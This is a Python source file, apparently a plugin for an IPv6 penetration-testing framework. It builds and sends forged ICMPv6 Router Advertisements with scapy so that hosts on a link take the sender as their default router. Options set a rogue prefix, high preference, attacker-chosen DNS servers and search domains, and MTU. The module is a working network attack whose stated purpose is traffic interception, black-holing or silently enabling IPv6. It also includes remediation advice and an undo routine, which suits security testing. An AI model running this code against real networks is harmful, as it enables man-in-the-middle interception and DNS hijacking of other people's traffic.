"""Rogue Router Advertisement (survey 2.2.1).

Root cause: ND has no authentication by default (RFC 3756). Any on-link node can send
an RA (ICMPv6 type 134) claiming to be a router, announcing a prefix, an RDNSS, or a
high preference. Receivers add it as a default router and/or autoconfigure addresses in
the announced prefix - redirecting traffic (MITM), black-holing it, or silently turning
IPv6 *on* on a network whose IPv4 firewalls never see it (RFC 7123).

This is the canonical reference plugin: it shows the full shape of a module (build /
options / remediation / undo).
"""
from __future__ import annotations

from typing import Callable

from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptDNSSL,
    ICMPv6NDOptMTU,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptRDNSS,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
)

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

_PREF = {"low": 3, "medium": 0, "high": 1}


class RogueRA(AttackPlugin):
    id = "nd-ra-rogue"
    name = "Rogue Router Advertisement"
    category = "nd"
    aliases = ("ra-rogue", "ra")
    description = (
        "Announce a forged RA (ICMPv6 134) as a rogue router / prefix / DNS, with "
        "optional high preference - redirect, black-hole, or silently enable IPv6."
    )
    survey_ref = "2.2.1"
    rfc_refs = (
        "RFC 4861 Sec 11.1",
        "RFC 4942 Sec 2.1.13",
        "RFC 7123",
        "RFC 6105",
    )
    efficacy = (
        "Link-local only: effective where RA-Guard/SEND is absent and hosts accept the rogue "
        "RA; a higher-preference legitimate router or RA-Guard defeats it."
    )
    severity = "high"
    dangerous = True
    requires_root = True
    undoable = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "advertised prefix (pref/len)",
                         default="2001:db8:dead:beef::/64"),
            PluginOption("lifetime", "router lifetime in seconds (0 = withdraw default router)",
                         default=1800, type=int),
            PluginOption("preference", "router preference", default="high",
                         choices=["low", "medium", "high"]),
            PluginOption("rdnss", "recursive DNS server IPv6 address(es), comma-separated",
                         default=None),
            PluginOption("dnssl", "DNS search domain(s), comma-separated (RFC 8106)",
                         default=None),
            PluginOption("mtu", "link MTU to advertise via ND MTU option (RFC 4861)",
                         default=None, type=int),
            PluginOption("managed", "set the Managed (M) flag (stateful DHCPv6)",
                         default=False, is_flag=True),
            PluginOption("other-config", "set the Other-config (O) flag (stateless DHCPv6)",
                         default=False, is_flag=True),
            PluginOption("dst", "destination IPv6 (default all-nodes ff02::1; or unicast victim)",
                         default=wire.ALL_NODES),
            PluginOption("dst-mac", "explicit L2 MAC for a unicast destination", default=None),
            PluginOption("src", "override source link-local address", default=None),
        ]

    # ---------------------------------------------------------------- build
    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac                       # resolved once by the runner
        src_ip = ctx.opt("src") or ctx.src_ip
        dst = ctx.opt("dst") or wire.ALL_NODES
        prefix, _, plen = ctx.opt("prefix", "2001:db8:dead:beef::/64").partition("/")
        plen = int(plen or 64)
        lifetime = int(ctx.opt("lifetime", 1800))
        prf = _PREF.get(ctx.opt("preference", "high"), 1)
        m_flag = 1 if ctx.opt("managed") else 0
        o_flag = 1 if ctx.opt("other-config") else 0

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        ip = IPv6(src=src_ip, dst=dst, hlim=255)
        ra = ICMPv6ND_RA(routerlifetime=lifetime, prf=prf, M=m_flag, O=o_flag, chlim=64)
        pkt = eth / ip / ra
        pkt /= ICMPv6NDOptPrefixInfo(prefixlen=plen, prefix=prefix, L=1, A=1,
                                     validlifetime=lifetime or 0,
                                     preferredlifetime=lifetime or 0)
        rdnss = ctx.opt("rdnss")
        if rdnss:
            servers = [s.strip() for s in str(rdnss).split(",") if s.strip()]
            if servers:
                pkt /= ICMPv6NDOptRDNSS(lifetime=lifetime or 0, dns=servers)
        dnssl = ctx.opt("dnssl")
        if dnssl:
            domains = [d.strip() for d in str(dnssl).split(",") if d.strip()]
            if domains:
                pkt /= ICMPv6NDOptDNSSL(lifetime=lifetime or 0, searchlist=domains)
        mtu = ctx.opt("mtu")
        if mtu is not None:
            pkt /= ICMPv6NDOptMTU(mtu=int(mtu))
        pkt /= ICMPv6NDOptSrcLLAddr(lladdr=src_mac)
        return [pkt]

    def remediation(self) -> str:
        return (
            "Deploy RA-Guard on switch ports (RFC 6105), ensuring it parses the full "
            "extension-header chain and drops incomplete first fragments (RFC 7113). "
            "SEND (RFC 3971) authenticates ND cryptographically but is rarely deployed."
        )

    # ---------------------------------------------------------------- undo
    def undo(self, ctx: AttackContext) -> Callable[[], None] | None:
        """Best-effort withdrawal: re-announce with Router Lifetime 0 AND deprecate the
        injected prefix (preferred/valid 0) and RDNSS (lifetime 0).

        Note the limit (RFC 4862 Sec 5.5.3): a host clamps a remotely-signalled valid
        lifetime, so SLAAC addresses already formed may linger; preferred-lifetime 0
        deprecates them immediately (no new connections), which is the most a remote
        attacker can revert.
        """
        src_mac = ctx.src_mac
        src_ip = ctx.opt("src") or ctx.src_ip
        dst = ctx.opt("dst") or wire.ALL_NODES
        prefix, _, plen = ctx.opt("prefix", "2001:db8:dead:beef::/64").partition("/")
        plen = int(plen or 64)
        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        withdraw = (eth / IPv6(src=src_ip, dst=dst, hlim=255)
                    / ICMPv6ND_RA(routerlifetime=0, prf=0)
                    / ICMPv6NDOptPrefixInfo(prefixlen=plen, prefix=prefix, L=1, A=1,
                                            validlifetime=0, preferredlifetime=0))
        rdnss = ctx.opt("rdnss")
        if rdnss:
            servers = [s.strip() for s in str(rdnss).split(",") if s.strip()]
            if servers:
                withdraw /= ICMPv6NDOptRDNSS(lifetime=0, dns=servers)
        dnssl = ctx.opt("dnssl")
        if dnssl:
            domains = [d.strip() for d in str(dnssl).split(",") if d.strip()]
            if domains:
                withdraw /= ICMPv6NDOptDNSSL(lifetime=0, searchlist=domains)
        withdraw /= ICMPv6NDOptSrcLLAddr(lladdr=src_mac)

        def _revert() -> None:
            wire.sendp_l2(withdraw, ctx.interface, verbose=ctx.verbose)

        return _revert
